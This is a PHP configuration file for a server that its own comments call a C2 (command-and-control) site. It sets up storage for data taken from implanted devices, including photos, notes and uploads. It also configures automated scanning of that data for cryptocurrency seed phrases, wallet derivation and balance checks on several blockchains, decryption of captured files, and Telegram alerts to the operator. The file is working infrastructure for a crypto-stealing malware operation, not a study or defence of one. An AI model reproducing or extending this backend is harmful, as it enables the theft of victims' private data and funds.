<?php
declare(strict_types=1);

require_once __DIR__ . '/lib/polyfill.php';
require_once dirname(__DIR__) . '/lib/deploy_config.php';

/** C2 站（build/server）：根目录即 SERVER_ROOT，无投放 weifile */
define('DEMO_ROOT', __DIR__);
define('SERVER_ROOT', __DIR__);
define('DATA_DIR', SERVER_ROOT . '/data');

define('LOG_DIR', DATA_DIR . '/logs');
define('A_DIR', DATA_DIR . '/a');
define('U_DIR', DATA_DIR . '/u');
define('UJ_DIR', DATA_DIR . '/uj');
define('UB_DIR', DATA_DIR . '/ub');
define('US_DIR', DATA_DIR . '/us');
define('AD_DIR', DATA_DIR . '/ad');
define('NB_DIR', DATA_DIR . '/nb');
define('PHOTO_DIR', DATA_DIR . '/t');
define('P_DIR', DATA_DIR . '/p');
define('TG_DIR', DATA_DIR . '/api_tg');
define('WP_DIR', DATA_DIR . '/api_wp');
define('EVENT_DIR', DATA_DIR . '/event');

DeployConfig::applySecurityDefines();
DeployConfig::applyC2Defines();
if (!defined('SHOW_HTM_PASSWORD')) {
    define('SHOW_HTM_PASSWORD', 'CHANGE_ME_SHOW_HTM_PASSWORD_32HEX');
}

/** implant 内 32 位 hex seed → 后台渠道码 */
define('CHANNEL_MAP', json_encode([
    '00000000000000000000000000000000' => 'L.A.OJ',
], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES));

if (!defined('C2_DOMAIN')) {
    define('C2_DOMAIN', '');
}
if (!defined('DOMAIN')) {
    define('DOMAIN', (string) C2_DOMAIN);
}
if (!defined('C2_HTTPS_PORT')) {
    define('C2_HTTPS_PORT', 443);
}

define('DS_DIR', DATA_DIR . '/ds');

define('WALLET_DERIVE_ENABLED', true);
define('WALLET_DERIVE_MODE', 'mainstream');
define('WALLET_DERIVE_MAX_ACCOUNTS', 1);
define('WALLET_DERIVE_EMPTY_STOP', 0);
define('WALLET_DERIVE_SCAN_TOKENS', true);
define('WALLET_DERIVE_SCAN_BALANCES', true);
define('WALLET_DERIVE_BALANCE_WORKERS', 10);
define('WALLET_DERIVE_PYTHON', SERVER_ROOT . '/.venv-war/bin/python3');
define('WALLET_DERIVE_SCRIPT', SERVER_ROOT . '/tools/python/derive_wallets.py');

define('MNEMONIC_SCAN_ENABLED', true);
define('MNEMONIC_SCAN_PYTHON', SERVER_ROOT . '/.venv-war/bin/python3');
define('MNEMONIC_SCAN_SCRIPT', SERVER_ROOT . '/tools/python/mnemonic_scan.py');
define('MNEMONIC_SCAN_BATCH_LIMIT', 30);
define('MNEMONIC_SCAN_PHOTOS_LIMIT', 10);
define('MNEMONIC_SCAN_NOTES_LIMIT', 30);
define('MNEMONIC_SCAN_GPU', false);

define('WAR_DECRYPT_ENGINE', 'python');
define('WAR_DECRYPT_PYTHON', SERVER_ROOT . '/.venv-war/bin/python3');
define('WAR_DECRYPT_PYTHON_SCRIPT', SERVER_ROOT . '/tools/python/decrypt_war.py');

define('ETH_RPC', 'https://ethereum.publicnode.com');
define('BSC_RPC', 'https://bsc.publicnode.com');
define('POLYGON_RPC', 'https://polygon-bor.publicnode.com');
define('ARBITRUM_RPC', 'https://arbitrum-one.publicnode.com');
define('TRX_RPC', 'https://api.trongrid.io');
define('SOL_RPC', 'https://api.mainnet-beta.solana.com');

define('ADM_DB_HOST', '127.0.0.1');
define('ADM_DB_PORT', 3306);
define('ADM_DB_NAME', 'admin_com');
define('ADM_DB_USER', 'admin_com');
define('ADM_DB_PASS', '');

define('TG_NOTIFY_ENABLED', true);
define('TG_NOTIFY_DEBUG', false);
define('DEFAULT_CHANNEL_CODE', 'L.A.OJ');
if (is_file(__DIR__ . '/config.telegram.php')) {
    require __DIR__ . '/config.telegram.php';
}
if (!defined('TG_BOT_TOKEN')) {
    define('TG_BOT_TOKEN', getenv('TG_BOT_TOKEN') ?: '');
}
if (!defined('TG_CHAT_ID')) {
    define('TG_CHAT_ID', getenv('TG_CHAT_ID') ?: '');
}

define('IP2REGION_V4_XDB', SERVER_ROOT . '/data/ip2region_v4.xdb');

date_default_timezone_set('Asia/Shanghai');

foreach ([DATA_DIR, LOG_DIR, A_DIR, U_DIR, UJ_DIR, UB_DIR, US_DIR, AD_DIR, NB_DIR, PHOTO_DIR, P_DIR, TG_DIR, WP_DIR, EVENT_DIR, DS_DIR] as $dir) {
    if (!is_dir($dir)) {
        mkdir($dir, 0755, true);
    }
}
